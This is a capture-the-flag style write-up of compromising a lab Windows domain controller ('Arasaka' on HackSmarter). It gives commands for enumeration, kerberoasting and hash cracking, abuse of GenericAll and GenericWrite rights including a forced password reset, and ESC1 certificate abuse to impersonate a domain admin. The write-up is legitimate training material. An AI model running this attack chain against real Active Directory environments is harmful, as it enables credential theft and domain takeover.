# Arasaka

---

*lab link:* https://www.hacksmarter.org/courses/f618f837-3060-40a3-81cf-31beeaadf37a/

---

### Port enumeration

Rustscan:

```bash
rustscan -a 10.1.142.84 -g -- -Pn
10.1.142.84 -> [53,88,135,139,389,464,445,593,636,3268,3269,3389,5985,9389,49282,49669,49664,64808,64821,64835,64809,64853]
```

Nmap:

```shell
sudo nmap -sTCV -Pn -open -T4 10.1.142.84 -p 53,88,135,139,389,464,445,593,636,3268,3269,3389,5985,9389,49282,49669,49664,64808,64821,64835,64809,64853                                                                            
Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-23 16:31 -0400
Nmap scan report for 10.1.142.84
Host is up (0.028s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-07-23 20:31:37Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Not valid before: 2025-09-21T15:35:32
|_Not valid after:  2026-09-21T15:35:32
|_ssl-date: TLS randomness does not represent time
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Not valid before: 2025-09-21T15:35:32
|_Not valid after:  2026-09-21T15:35:32
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Not valid before: 2025-09-21T15:35:32
|_Not valid after:  2026-09-21T15:35:32
|_ssl-date: TLS randomness does not represent time
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Not valid before: 2025-09-21T15:35:32
|_Not valid after:  2026-09-21T15:35:32
|_ssl-date: TLS randomness does not represent time
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Not valid before: 2026-07-22T20:24:50
|_Not valid after:  2027-01-21T20:24:50
|_ssl-date: 2026-07-23T20:33:05+00:00; -1s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: HACKSMARTER
|   NetBIOS_Domain_Name: HACKSMARTER
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: hacksmarter.local
|   DNS_Computer_Name: DC01.hacksmarter.local
|   DNS_Tree_Name: hacksmarter.local
|   Product_Version: 10.0.20348
|_  System_Time: 2026-07-23T20:32:25+00:00
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        .NET Message Framing
49282/tcp open  msrpc         Microsoft Windows RPC
49664/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
64808/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
64809/tcp open  msrpc         Microsoft Windows RPC
64821/tcp open  msrpc         Microsoft Windows RPC
64835/tcp open  msrpc         Microsoft Windows RPC
64853/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
```

### SMB enumeration

No internsting share.

![[Pasted image 20260723165108.png]]

but we can enumerate domain users and their description, from which i created a list of users.

```bash
netexec smb 10.1.142.84 -u 'faraday' -p 'hacksmarter123' --users
```

![[Pasted image 20260723165356.png]]

### Bloodhound

using Netexec with provided credentials to generate bloodhound files.

```
netexec ldap 10.1.142.84 -u 'faraday' -p 'hacksmarter123' --bloodhound -c All --dns-server 10.1.142.84
```

Found a kerberoastable user "alt.svc" who have a GenericAll control over "yorinobu".

![[Pasted image 20260723164808.png]]

![[Pasted image 20260723165004.png]]

And "yorinobu" have GenericWrite control over "soulkiller.svc".

![[Pasted image 20260723165615.png]]

But nothing interesting for "soulkiller.svc" user.

### Kerberoasting

Using GetUsersSPNs.py, we're able to get a Kerberos hash for the user "alt.svc"

![[Pasted image 20260724102502.png]]

and cracking it with Hashcat is a success.

```bash
hashcat -a 0 kerberoast.hash ~/tools/wordlist/rockyouAH9BF3.txt 
```

![[Pasted image 20260724102643.png]]

Credential are well valid.

![[Pasted image 20260724103050.png]]

### Abusing GenericAll

Abusing GenericAll of "alt.svc" over "yorinobu" using Targetedkerberoast.py.

![[Pasted image 20260724103326.png]]

```bash
targetedKerberoast.py -v -d hacksmarter.local -u alt.svc -p <password>
```

And we got a hash for "yorinobu"

![[Pasted image 20260724103836.png]]

but Hashcat didn't succeed.

![[Pasted image 20260724104210.png]]

So let's try to change the password instead.

![[Pasted image 20260724104303.png]]

```bash
net rpc password "Yorinobu" 'Passw0rd!' -U "hacksmarter.local"/"alt.svc"%"<password>" -S DC01.hacksmarter.local
```

no error, and it is validated with Netexec.

![[Pasted image 20260724104744.png]]

### Abusing GenericWrite

Now lets move to "soulkiller.src" abusing "yorinobu" GenericWrite over it.

![[Pasted image 20260724104951.png]]

lets use again Targetedkerberoast.py.

```bash
targetedKerberoast.py -v -d hacksmarter.local -u Yorinobu -p 'Passw0rd!'
```

And we've got the hash

![[Pasted image 20260724105322.png]]

Hashcat was a success this time

![[Pasted image 20260724105429.png]]

Credential are valid.

![[Pasted image 20260724105616.png]]

I started thinking that I'm on a rabbit hole trail since the begging but then, i remembered the description of this last compromised user (that why taking notes is importing) :

![[Pasted image 20260724110501.png]]

### ADCS Abuse

Using Certify in order to enumerate CA  on this DC and any vulnerable template.

```bash
certipy-ad find -u 'Soulkiller.svc@hacksmarter.local' -p '<password>' -dc-ip 10.1.142.84 -enabled -vulnerable
```

![[Pasted image 20260724110922.png]]

And we have an ESC1 vulnerability on a template which can grant as a certificate to impersonate a domain admin since "soulkiller.svc" can enroll it.

![[Pasted image 20260724111006.png]]

Next we need to request a certificate with a domain admin UPN (or SID).
We can see in bloodhound result the user "the_emperor" as a domain admin, which I will be targeting.

![[Pasted image 20260724112511.png]]

Success! now, let's authenticate using created PFX file. And we've got, his highness, "the_emperor" hash.

![[Pasted image 20260724112715.png]]

And finally, connecting using Psexecsvc.py and WE ARE "NT AUTHORITY\SYSTEM"!!!
*note : impacket-psexec did fail to launch, that why Im using an alternative* 

![[Pasted image 20260724112332.png]]

I will lets guess where the root.txt will be availble

---

Happy Hunting!

---
*reference and tools:*

https://ring0shady.github.io/posts/adcs-complete-attack-guide/#esc1--enrollee-supplies-subject--client-authentication
https://orange-cyberdefense.github.io/ocd-mindmaps/img/mindmap_ad_dark_classic_2025.03.excalidraw.svg
https://github.com/sensepost/susinternals/blob/main/psexecsvc.py
https://github.com/ShutdownRepo/targetedKerberoast